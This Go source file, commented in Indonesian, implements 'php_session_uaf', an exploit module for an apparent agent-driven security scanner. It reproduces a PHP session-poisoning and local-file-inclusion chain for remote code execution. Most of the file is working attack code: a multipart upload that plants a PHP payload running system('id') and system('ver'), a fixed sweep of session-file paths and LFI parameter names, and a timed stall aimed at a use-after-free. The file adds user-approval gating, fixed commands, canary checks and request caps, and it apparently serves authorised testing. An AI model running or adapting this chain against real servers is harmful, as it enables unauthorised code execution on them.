package tools

// php_session_uaf — reproduksi rantai php2shell (CVE-2026-109618 /
// CVE-2026-109619) pada URL milik user.
//
// EKSPLOITASI NATIVE, BOUNDED (DESIGN/SECURITY.md §8):
//   - RiskLevel=high → gate manifest M-A (persetujuan user per task).
//   - Payload DIBANGUN tool dan TETAP: kunci sesi
//     `x<?php echo '<canary>';system('id');system('ver');echo '<canary>';?>`
//     — hanya canary acak per-run + perintah recon tetap `id`/`ver`.
//     TIDAK ADA relay perintah arbitrer dari model.
//   - Korpus path file sesi dan nama param LFI juga TETAP (slice, bukan
//     map): model hanya memilih target dan — bila mau — nama param fokus.
//     TIDAK ADA jalur memilih file atau path arbitrer.
//   - Konfirmasi berlapis:
//     1. upload multipart berisi PHP_SESSION_UPLOAD_PROGRESS (kunci
//        berisi PHP) — PHP menulis kunci itu ke file sesi;
//     2. selama upload masih berjalan (file sesi hanya memuat kunci
//        selama itu), include file sesi via param LFI — penutup multipart
//        sengaja ditahan sampai sapuan selesai;
//     3. bukti = canary per-run di respons + signature `id` (uid=/gid=)
//        atau `ver` (Microsoft Windows [Version …); respons yang
//        membocorkan SOURCE sesi (`<?php`) ditolak;
//     4. verifikasi = canary KEDUA pada SID baru (rantai diulang) —
//        hit yang tidak lolos verifikasi tidak pernah dilaporkan.
//   - Jeda `stall_ms` (> session.upload_progress.min_freq, default 1 s)
//     menyentuh jalur rentan UAF. 5xx/reset selama upload bertahap
//     dilaporkan sebagai INDIKATOR crash saja — black-box tidak bisa
//     membuktikan UAF, dan indikator itu tidak pernah menjadi konfirmasi.
//   - Cap request keras per target; preview ≤ 500 karakter.

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"time"

	"agent1337/internal/registry"
)

const (
	// phpSessionMaxReqPerTarget: anggaran request per target. Biaya pass
	// penuh yang DIJAMIN muat (TestPHPSessionCapCoversFullPass menjaga
	// sinkron):
	//
	//	baseline GET (sekaligus ambil PHPSESSID)        = 1
	//	upload poison (konfirmasi)                     = 1
	//	sapuan LFI 10 param × 7 path sesi              = 70
	//	verifikasi: GET SID + upload + ≤3 LFI          = 5
	//	------------------------------------------------------
	//	total                                          = 77
	//
	// Cap 80 menyisakan ruang kepala. Cap membatasi trafik (anti-spam),
	// bukan menjamin enumerasi: sapuan berhenti pada hit pertama, saat
	// upload berakhir, atau saat cap tercapai; urutan tetap (slice) →
	// deterministik.
	phpSessionMaxReqPerTarget = 80

	// phpSessionReserve: anggaran yang DIPESAN untuk verifikasi (GET SID
	// + upload + ≤3 percobaan LFI) + 2 cadangan. Loop konfirmasi berhenti
	// di cap−reserve supaya hit di ujung anggaran tetap bisa diverifikasi.
	phpSessionReserve = 8

	phpSessionPreviewLen = 500

	// phpSessionUploadChunks: jumlah potongan body multipart. Upload
	// di-stream bertahap; penutup multipart ditahan sampai sapuan LFI
	// selesai, karena file sesi hanya memuat kunci SELAMA upload berjalan.
	phpSessionUploadChunks = 24
	phpSessionChunkDelay   = 40 * time.Millisecond

	// phpSessionLFIStartDelay: jeda sebelum include pertama, memberi PHP
	// waktu menulis progress entry (flush pertama) ke file sesi.
	phpSessionLFIStartDelay = 250 * time.Millisecond

	// phpSessionMaxHold: batas atas penahanan penutup multipart. Jendela
	// include mengikuti sapuan LFI (ditutup pemanggil saat sapuan selesai);
	// angka ini mencegah upload menggantung bila target sangat lambat.
	phpSessionMaxHold = 8 * time.Second

	// phpSessionUploadPayload: ukuran file part (byte) — cukup untuk
	// beberapa FILE_DATA event tanpa membebani target.
	phpSessionUploadPayload = 64 * 1024

	phpSessionBoundary = "----Agent1337PHP2Shell"
)

// phpSessionPaths: path file sesi TETAP — urutan tetap (determinisme),
// path paling umum dulu. %s = SID.
var phpSessionPaths = []string{
	"/var/lib/php/sessions/sess_%s", // Debian/Ubuntu
	"/tmp/sess_%s",                  // generik
	"/var/lib/php5/sessions/sess_%s",
	"/var/lib/php/session/sess_%s", // RHEL/CentOS
	"/var/tmp/sess_%s",
	"/run/php/sess_%s", // Alpine/Arch
	"C:/Windows/Temp/sess_%s",
}

// phpSessionParams: nama param LFI TETAP — urutan tetap (determinisme),
// nama paling sering muncul dulu.
var phpSessionParams = []string{
	"page", "file", "include", "path", "template",
	"lang", "view", "p", "doc", "load",
}

// phpSessionPayload kunci sesi: prefix `x` menjaga parser nama variabel
// sesi, lalu blok PHP. Canary dibangun tool; perintah selalu recon tetap.
func phpSessionPayload(canary string) string {
	return "x<?php echo '" + canary + "';system('id');system('ver');echo '" + canary + "';?>"
}

// phpSessionBody body multipart: progress field HARUS lebih dulu (RFC
// 1867) supaya PHP menulis kunci sebelum FILE_DATA, lalu satu file part.
func phpSessionBody(canary string) []byte {
	var b bytes.Buffer
	fmt.Fprintf(&b, "--%s\r\n", phpSessionBoundary)
	b.WriteString("Content-Disposition: form-data; name=\"PHP_SESSION_UPLOAD_PROGRESS\"\r\n\r\n")
	b.WriteString(phpSessionPayload(canary))
	b.WriteString("\r\n")
	fmt.Fprintf(&b, "--%s\r\n", phpSessionBoundary)
	b.WriteString("Content-Disposition: form-data; name=\"file\"; filename=\"a.bin\"\r\n")
	b.WriteString("Content-Type: application/octet-stream\r\n\r\n")
	b.Write(bytes.Repeat([]byte("X"), phpSessionUploadPayload))
	fmt.Fprintf(&b, "\r\n--%s--\r\n", phpSessionBoundary)
	return b.Bytes()
}

// phpSessionChunkSplit memecah body menjadi ≤phpSessionUploadChunks
// potongan berukuran hampir sama. Potongan pertama selalu memuat progress
// field (bagian terkecil dari body).
func phpSessionChunkSplit(body []byte) [][]byte {
	if len(body) == 0 {
		return nil
	}
	n := phpSessionUploadChunks
	size := (len(body) + n - 1) / n
	if size < 1 {
		size = 1
	}
	out := make([][]byte, 0, n)
	for i := 0; i < len(body); i += size {
		end := i + size
		if end > len(body) {
			end = len(body)
		}
		out = append(out, body[i:end])
	}
	return out
}

// phpSessionUpload mengirim body multipart bertahap. Jeda `stall` disisipkan
// setelah potongan pertama data file — itulah jendela UAF. Potongan TERAKHIR
// (penutup multipart) ditahan sampai `hold` ditutup pemanggil atau
// phpSessionMaxHold lewat: progress entry PHP hanya hidup selama upload
// berjalan, jadi jendela include selebar sapuan LFI, bukan durasi tetap.
// Konteks yang dibatalkan (mis. setelah konfirmasi) menghentikan upload.
func phpSessionUpload(ctx context.Context, c *vulnClient, target, sid, canary string, stall time.Duration, hold <-chan struct{}) (int, error) {
	body := phpSessionBody(canary)
	chunks := phpSessionChunkSplit(body)
	pr, pw := io.Pipe()

	req, err := http.NewRequestWithContext(ctx, http.MethodPost, target, pr)
	if err != nil {
		_ = pr.Close()
		return 0, err
	}
	// Content-Length diketahui → body di-stream tanpa chunked encoding.
	req.ContentLength = int64(len(body))
	req.Header.Set("Content-Type", "multipart/form-data; boundary="+phpSessionBoundary)
	req.Header.Set("Cookie", "PHPSESSID="+sid)
	ua := c.ua
	if ua == "" {
		ua = "Agent1337-vulnprobe/1.2"
	}
	req.Header.Set("User-Agent", ua)

	go func() {
		defer pw.Close()
		for i, ch := range chunks {
			if _, err := pw.Write(ch); err != nil {
				return
			}
			// Jeda panjang setelah potongan data file pertama: dua
			// FILE_DATA event terpisah > min_freq.
			d := phpSessionChunkDelay
			if i == 1 {
				d = stall
			}
			if d > 0 {
				select {
				case <-time.After(d):
				case <-ctx.Done():
					_ = pw.CloseWithError(ctx.Err())
					return
				}
			}
			// Tahan potongan sebelum penutup selama sapuan LFI berjalan.
			if hold != nil && len(chunks) >= 3 && i == len(chunks)-2 {
				select {
				case <-hold:
				case <-time.After(phpSessionMaxHold):
				case <-ctx.Done():
					_ = pw.CloseWithError(ctx.Err())
					return
				}
			}
		}
	}()

	resp, err := c.h.Do(req)
	if err != nil {
		return 0, err
	}
	defer resp.Body.Close()
	_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, cvePocMaxBody))
	return resp.StatusCode, nil
}

// phpSessionSID mengambil PHPSESSID dari Set-Cookie (bila server sudah
// memulai sesi). Kosong → pemanggil memakai SID acak (session.use_strict_mode
// default 0 menerima SID dari klien).
func phpSessionSID(hdr http.Header) string {
	for _, c := range hdr.Values("Set-Cookie") {
		for _, part := range strings.Split(c, ";") {
			part = strings.TrimSpace(part)
			if v, ok := strings.CutPrefix(part, "PHPSESSID="); ok && v != "" {
				return v
			}
		}
	}
	return ""
}

// phpSessionRandSID: SID 32 hex acak per-run.
func phpSessionRandSID() string {
	raw := make([]byte, 16)
	_, _ = rand.Read(raw)
	return hex.EncodeToString(raw)
}

// phpSessionLFITarget menambahkan param LFI ke URL target. Nilai path
// file sesi di-encode oleh url.Values (target men-decode-nya).
func phpSessionLFITarget(rawurl, param, sessPath string) (string, error) {
	u, err := url.Parse(rawurl)
	if err != nil {
		return "", err
	}
	q := u.Query()
	q.Set(param, sessPath)
	u.RawQuery = q.Encode()
	return u.String(), nil
}

// phpSessionHit: bukti eksekusi = canary per-run + signature perintah
// recon. Source sesi yang bocor (`<?php`) ditolak — file yang dibaca
// mentah memuat canary tapi tidak pernah memuat output `id`/`ver`.
func phpSessionHit(body, canary string) bool {
	if !strings.Contains(body, canary) {
		return false
	}
	if strings.Contains(body, "<?php") {
		return false
	}
	return cmdHasIDOutput(body) || cmdHasVerOutput(body)
}

// phpSessionPreview mengambil baris output recon untuk kutipan.
func phpSessionPreview(body string) string {
	if line, ok := exploitSigLine(body, "uid=", phpSessionPreviewLen); ok {
		return line
	}
	if line, ok := exploitSigLine(body, "microsoft windows [version", phpSessionPreviewLen); ok {
		return line
	}
	return exploitPrintable(body, phpSessionPreviewLen)
}

// phpSessionCrashErr: error jaringan yang menandakan koneksi diputus
// paksa — indikator crash, bukan bukti UAF. Timeout TIDAK termasuk.
func phpSessionCrashErr(err error) bool {
	if err == nil {
		return false
	}
	s := strings.ToLower(err.Error())
	return strings.Contains(s, "connection reset") ||
		strings.Contains(s, "broken pipe") ||
		strings.Contains(s, "unexpected eof")
}

// phpVersion: versi PHP hasil fingerprint.
type phpVersion struct {
	raw                 string
	major, minor, patch int
}

// phpVersionRe menangkap bentuk `PHP/8.4.4` (header X-Powered-By) dan
// `PHP 8.4.4` (badan halaman). Hanya angka; tidak ada input bebas.
var phpVersionRe = regexp.MustCompile(`(?i)PHP[/ ](\d+)\.(\d+)\.(\d+)`)

func phpVersionFind(s string) (phpVersion, bool) {
	m := phpVersionRe.FindStringSubmatch(s)
	if m == nil {
		return phpVersion{}, false
	}
	major, _ := strconv.Atoi(m[1])
	minor, _ := strconv.Atoi(m[2])
	patch, _ := strconv.Atoi(m[3])
	return phpVersion{raw: m[1] + "." + m[2] + "." + m[3], major: major, minor: minor, patch: patch}, true
}

// phpVersionAffected: rentang dari advisory (8.2 < 8.2.35, 8.3 < 8.3.36,
// 8.4 < 8.4.27, 8.5 < 8.5.12; ≤8.1 EOL tanpa backport). Versi saja BUKAN
// bukti kerentanan — hanya gerbang fingerprint.
func phpVersionAffected(v phpVersion) bool {
	switch v.major {
	case 5:
		return v.minor >= 4 // session.upload_progress sejak 5.4
	case 6, 7:
		return true
	case 8:
		switch v.minor {
		case 0, 1:
			return true
		case 2:
			return v.patch < 35
		case 3:
			return v.patch < 36
		case 4:
			return v.patch < 27
		case 5:
			return v.patch < 12
		default:
			return false // 8.6+ di luar rentang advisory
		}
	default:
		return false
	}
}

// phpSessionFingerprint mencari versi PHP di header dulu, lalu badan
// baseline (banyak halaman menampilkan phpversion()).
func phpSessionFingerprint(hdr http.Header, body string) (phpVersion, bool) {
	if v, ok := phpVersionFind(hdr.Get("X-Powered-By")); ok {
		return v, true
	}
	return phpVersionFind(body)
}

// PHPSessionUAF membuat tool `php_session_uaf`.
func PHPSessionUAF() *registry.Tool {
	return &registry.Tool{
		Name:        "php_session_uaf",
		Version:     "1.0.0",
		Category:    "web",
		Kind:        registry.KindScanner,
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1190",
		MitreName:   "Exploit Public-Facing Application",
		ChainStates: []string{"confirmed", "cmd_output"},
		MaxTargets:  exploitMaxTargets,
		Description: "Reproduce the php2shell chain for CVE-2026-109618 / CVE-2026-109619 on user-approved PHP URLs: a fixed tool-built multipart upload sets PHP_SESSION_UPLOAD_PROGRESS to a canary payload, and a fixed corpus of session-file paths is included through a fixed corpus of LFI parameter names while the upload is in flight. Proof requires the per-run canary plus id/ver output and is re-verified with a second independent canary on a fresh session ID; session source leaked without execution is rejected. The paced upload uses a deliberate stall above session.upload_progress.min_freq; a 5xx or reset during it is reported only as a crash indicator and never as confirmation (the UAF itself cannot be proven black-box). No arbitrary command, file, or path relay; hard request cap per target. Requires user approval.",
		Params: []registry.Param{
			{Name: "targets", Type: registry.ParamURL, Required: true,
				Description: "Target PHP URL(s), http(s)://host/path (user-defined targets only); the poisoned multipart upload and the LFI include are sent to this URL; may reference a previous task with task:<task_id>"},
			{Name: "params", Type: registry.ParamString, Default: "",
				Description: "Comma-separated LFI parameter names to focus on; names not present in the URL are added as new query params. Default: the fixed corpus page,file,include,path,template,lang,view,p,doc,load"},
			{Name: "stall_ms", Type: registry.ParamInt, Default: int64(1200), Min: i64(0), Max: i64(5000),
				Description: "Deliberate pause between two upload chunks in milliseconds (the UAF arming window). Must exceed session.upload_progress.min_freq (1 s) to reach the vulnerable path; 0 disables the UAF trigger but keeps the session-poison + LFI chain"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(8000), Min: i64(500), Max: i64(30000),
				Description: "Per-request timeout in milliseconds (the paced upload gets this plus the upload window)"},
		},
		Run: runPHPSessionUAF,
	}
}

// phpSessionResult satu baris artifact php_session_uaf.jsonl.
type phpSessionResult struct {
	Target      string `json:"target"`
	State       string `json:"state,omitempty"` // confirmed | fingerprint | none
	Technique   string `json:"technique,omitempty"`
	Param       string `json:"param,omitempty"`
	SessionPath string `json:"session_path,omitempty"`
	PHPVersion  string `json:"php_version,omitempty"`
	Evidence    string `json:"evidence,omitempty"`
	Preview     string `json:"preview,omitempty"`
	Requests    int    `json:"requests"`
	Note        string `json:"note,omitempty"`
}

type phpSessionOutcome struct {
	result   phpSessionResult
	rows     []registry.Row
	counters map[string]int64
}

func runPHPSessionUAF(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	urls, err := exploitTargets(in.Params, ev)
	if err != nil {
		return registry.Output{}, err
	}
	if len(urls) == 0 {
		return registry.Output{}, fmt.Errorf("targets kosong")
	}

	timeoutMs := intParam(in.Params, "timeout_ms", 8000)
	if timeoutMs < 500 {
		timeoutMs = 500
	}
	if timeoutMs > 30000 {
		timeoutMs = 30000
	}
	stallMs := intParam(in.Params, "stall_ms", 1200)
	if stallMs < 0 {
		stallMs = 0
	}
	if stallMs > 5000 {
		stallMs = 5000
	}
	stall := time.Duration(stallMs) * time.Millisecond

	client := newExploitClient()
	client.h.Timeout = time.Duration(timeoutMs) * time.Millisecond

	// Client terpisah untuk upload bertahap: timeout harus mencakup
	// seluruh jendela upload (chunk delay + stall + penahanan penutup
	// selama sapuan), bukan satu request.
	uploadClient := newExploitClient()
	uploadClient.h.Timeout = time.Duration(timeoutMs)*time.Millisecond + stall +
		time.Duration(phpSessionUploadChunks)*phpSessionChunkDelay + phpSessionMaxHold + 5*time.Second

	params := exploitFocusParams(strParam(in.Params, "params", ""))
	if len(params) == 0 {
		params = phpSessionParams
	}

	counters := map[string]int64{}
	var results []phpSessionResult
	var samples []string
	for i, target := range urls {
		if err := ctx.Err(); err != nil {
			return registry.Output{}, fmt.Errorf("dibatalkan")
		}
		ev.Progress(int64(i), int64(len(urls)))
		oc := phpSessionOne(ctx, client, uploadClient, target, params, stall)
		for k, v := range oc.counters {
			counters[k] += v
			ev.Counter(k, v)
		}
		for _, r := range oc.rows {
			ev.Row(r)
		}
		results = append(results, oc.result)
		if oc.result.State == "confirmed" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("confirmed php2shell (session poison + LFI) @ %s (param=%s path=%s) — %s",
				oc.result.Target, oc.result.Param, oc.result.SessionPath, oc.result.Preview))
		}
		if oc.result.PHPVersion != "" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("PHP %s terdeteksi @ %s (fingerprint; versi saja bukan bukti UAF)",
				oc.result.PHPVersion, oc.result.Target))
		}
	}
	ev.Progress(1, 1)

	if len(samples) == 0 {
		samples = append(samples, "tidak ada rantai php2shell yang terkonfirmasi")
	}

	notes := []string{
		"Eksploitasi BOUNDED: payload sesi dibangun tool (canary + perintah recon tetap id/ver) dan korpus path file sesi + nama param LFI TETAP — tidak ada jalur memilih perintah, file, atau path arbitrer dari model",
		fmt.Sprintf("cap keras %d request/target (%d dipesan untuk verifikasi), %d target — sapuan berhenti pada hit pertama, upload yang berakhir, atau cap", phpSessionMaxReqPerTarget, phpSessionReserve, exploitMaxTargets),
		"rantai: multipart PHP_SESSION_UPLOAD_PROGRESS (kunci berisi blok PHP) → include file sesi via param LFI selama upload; penutup multipart ditahan sampai sapuan selesai; konfirmasi = canary per-run + signature id/ver, diverifikasi canary KEDUA pada SID baru",
		"respons yang membocorkan SOURCE sesi (memuat `<?php`) selalu ditolak — file yang dibaca mentah tidak pernah memuat output perintah",
		fmt.Sprintf("jeda upload %d ms (> session.upload_progress.min_freq 1 s menyentuh jalur rentan UAF; 0 mematikan trigger)", stallMs),
		"5xx/reset selama upload bertahap hanyalah INDIKATOR crash — UAF tidak dapat dibuktikan black-box dan indikator itu tidak pernah menjadi konfirmasi",
	}

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		path := filepath.Join(in.Workdir, "php_session_uaf.jsonl")
		if err := writeJSONL(path, results); err != nil {
			ev.Log("warn", "gagal menulis php_session_uaf.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "php_session_uaf.jsonl", len(results)))
		}
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "php_session_uaf", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
		},
		Artifacts: artifacts,
	}, nil
}

// phpSessionOne memproses satu target: baseline + fingerprint → upload
// poison + sapuan LFI → verifikasi canary kedua, berhenti di konfirmasi
// pertama. Deterministik: urutan param/path tetap (slice); canary/SID acak
// hanya mengisi payload, bukan urutan.
func phpSessionOne(ctx context.Context, c, uploadClient *vulnClient, target string, params []string, stall time.Duration) phpSessionOutcome {
	oc := phpSessionOutcome{counters: map[string]int64{}}
	oc.result = phpSessionResult{Target: target}
	used := 0
	finish := func() phpSessionOutcome {
		oc.result.Requests = used
		return oc
	}
	fail := func(msg string) phpSessionOutcome {
		oc.result.State = "none"
		oc.result.Note = msg
		oc.counters["errors"]++
		oc.rows = append(oc.rows, registry.Row{Target: target, State: "error", Detail: sanitizeDetail(msg)})
		return finish()
	}
	note := func(msg string) {
		if oc.result.Note == "" {
			oc.result.Note = msg
		} else {
			oc.result.Note += "; " + msg
		}
	}

	// Baseline: sekaligus mengambil PHPSESSID yang dipakai server.
	_, hdr, base, err := exploitFetch(ctx, c, target, &used, phpSessionMaxReqPerTarget)
	if err != nil {
		return fail("baseline tidak dapat diambil (target mati/timeout?)")
	}
	sid := phpSessionSID(hdr)
	if sid == "" {
		sid = phpSessionRandSID()
	}

	// Fingerprint versi: gerbang informatif, BUKAN bukti.
	if v, ok := phpSessionFingerprint(hdr, base); ok {
		oc.result.PHPVersion = v.raw
		if phpVersionAffected(v) {
			oc.counters["fingerprint"]++
			oc.rows = append(oc.rows, registry.Row{
				Target: target, State: "fingerprint",
				Detail: sanitizeDetail(fmt.Sprintf("PHP %s berada di rentang rentan (versi saja bukan bukti UAF)", v.raw)),
				Extra:  extraJSON(map[string]any{"php_version": v.raw}),
			})
		} else {
			note(fmt.Sprintf("PHP %s di luar rentang rentan advisory — rantai tetap dicoba (header bisa tidak akurat)", v.raw))
		}
	}

	// ---- Konfirmasi: upload poison + sapuan LFI ------------------------
	confirmCap := phpSessionMaxReqPerTarget - phpSessionReserve
	canary1 := exploitCanary()
	upCtx, upCancel := context.WithCancel(ctx)
	// hold menjaga penutup multipart tetap terbuka selama sapuan: progress
	// entry PHP hanya ada selama upload berjalan.
	hold := make(chan struct{})
	resCh := make(chan struct {
		status int
		err    error
	}, 1)
	go func() {
		status, err := phpSessionUpload(upCtx, uploadClient, target, sid, canary1, stall, hold)
		resCh <- struct {
			status int
			err    error
		}{status, err}
	}()

	time.Sleep(phpSessionLFIStartDelay)

	hitParam, hitTmpl, hitPath := "", "", ""
	uploadDone := false
	uploadStatus, uploadErr := 0, error(nil)
	exhausted := false

	for _, param := range params {
		if hitParam != "" || uploadDone || exhausted {
			break
		}
		for _, tmpl := range phpSessionPaths {
			if ctx.Err() != nil {
				break
			}
			if used >= confirmCap {
				exhausted = true
				break
			}
			sessPath := fmt.Sprintf(tmpl, sid)
			u, uerr := phpSessionLFITarget(target, param, sessPath)
			if uerr != nil {
				continue
			}
			_, _, body, ferr := exploitFetch(ctx, c, u, &used, confirmCap)
			if errors.Is(ferr, errExploitBudget) {
				exhausted = true
				break
			}
			if ferr == nil && phpSessionHit(body, canary1) {
				hitParam, hitTmpl, hitPath = param, tmpl, sessPath
				break
			}
			select {
			case res := <-resCh:
				uploadDone, uploadStatus, uploadErr = true, res.status, res.err
			default:
			}
			if uploadDone {
				break
			}
		}
	}

	if hitParam != "" {
		// Upload pertama dihentikan: verifikasi memakai SID baru, dan
		// membiarkannya selesai hanya menghapus progress entry tanpa guna.
		upCancel()
	} else {
		// Tanpa hit: lepaskan penahan supaya upload selesai secara alami —
		// indikator crash (5xx/reset) hanya sah bila hasilnya teramati.
		close(hold)
		if !uploadDone {
			window := stall + time.Duration(phpSessionUploadChunks)*phpSessionChunkDelay + 2*time.Second
			select {
			case res := <-resCh:
				uploadStatus, uploadErr = res.status, res.err
				uploadDone = true
			case <-ctx.Done():
			case <-time.After(window):
			}
		}
		upCancel()
	}

	if hitParam == "" {
		// Indikator crash (bukan konfirmasi): hanya bila hasil upload
		// benar-benar teramati dan task masih berjalan.
		if uploadDone && ctx.Err() == nil && !errors.Is(uploadErr, context.Canceled) {
			if uploadStatus >= 500 || phpSessionCrashErr(uploadErr) {
				oc.counters["uaf_crash_indicator"]++
				oc.rows = append(oc.rows, registry.Row{
					Target: target, State: "crash_indicator",
					Detail: sanitizeDetail(fmt.Sprintf("5xx/reset selama upload bertahap (status=%d) — indikator crash saja, BUKAN konfirmasi UAF", uploadStatus)),
				})
			}
		}
		if exhausted {
			note("anggaran request habis sebelum sapuan selesai — cakupan terbatas")
		} else {
			note("tidak ada rantai php2shell yang terkonfirmasi pada target ini")
		}
		oc.result.State = "none"
		return finish()
	}

	// ---- Verifikasi: SID baru + canary KEDUA, param/path yang sama -----
	oc.result.Technique = "session_lfi"
	oc.result.Param = hitParam
	oc.result.SessionPath = hitPath

	verified := false
	verifyBody := ""
	_, hdr2, _, err2 := exploitFetch(ctx, c, target, &used, phpSessionMaxReqPerTarget)
	if err2 == nil {
		sid2 := phpSessionSID(hdr2)
		if sid2 == "" {
			sid2 = phpSessionRandSID()
		}
		canary2 := exploitCanary()
		vCtx, vCancel := context.WithCancel(ctx)
		vHold := make(chan struct{})
		vCh := make(chan struct {
			status int
			err    error
		}, 1)
		go func() {
			status, err := phpSessionUpload(vCtx, uploadClient, target, sid2, canary2, stall, vHold)
			vCh <- struct {
				status int
				err    error
			}{status, err}
		}()
		time.Sleep(phpSessionLFIStartDelay)

		// ≤3 percobaan pada param+path yang sama (reserve menganggarkan
		// tiga): menyerap race penulisan progress entry.
		vPath := fmt.Sprintf(hitTmpl, sid2)
	verifyLoop:
		for attempt := 0; attempt < 3; attempt++ {
			if ctx.Err() != nil {
				break
			}
			u, uerr := phpSessionLFITarget(target, hitParam, vPath)
			if uerr != nil {
				break
			}
			_, _, vbody, verr := exploitFetch(ctx, c, u, &used, phpSessionMaxReqPerTarget)
			if errors.Is(verr, errExploitBudget) {
				break
			}
			if verr == nil && phpSessionHit(vbody, canary2) {
				verified = true
				verifyBody = vbody
				break
			}
			select {
			case <-vCh:
				break verifyLoop // upload selesai — kunci sesi dibersihkan
			case <-time.After(200 * time.Millisecond):
			}
		}
		vCancel()
		select {
		case <-vCh:
		case <-time.After(5 * time.Second):
		}
	}

	if !verified {
		oc.counters["unverified_hits"]++
		oc.result.State = "none"
		note("signature eksekusi terlihat tapi verifikasi canary kedua (SID baru) gagal — tidak dilaporkan sebagai temuan")
		return finish()
	}

	oc.result.State = "confirmed"
	oc.result.Evidence = fmt.Sprintf("canary per-run + output perintah recon di respons include; diverifikasi canary KEDUA pada SID baru (param=%s, path=%s)", hitParam, hitPath)
	oc.result.Preview = phpSessionPreview(verifyBody)
	oc.counters["confirmed"]++
	oc.rows = append(oc.rows, registry.Row{
		Target: target, State: "confirmed",
		Detail: sanitizeDetail(fmt.Sprintf("php2shell: session poison + LFI → eksekusi kode (param=%s, path=%s)", hitParam, hitPath)),
		Extra:  extraJSON(map[string]any{"technique": "session_lfi", "param": hitParam, "session_path": hitPath}),
	})
	oc.counters["cmd_output"]++
	cmdLabel := "id"
	if !cmdHasIDOutput(verifyBody) && cmdHasVerOutput(verifyBody) {
		cmdLabel = "ver"
	}
	oc.rows = append(oc.rows, registry.Row{
		Target: target, State: "cmd_output",
		Detail: sanitizeDetail(oc.result.Preview),
		Extra:  extraJSON(map[string]any{"command": cmdLabel, "preview": oc.result.Preview}),
	})
	return finish()
}
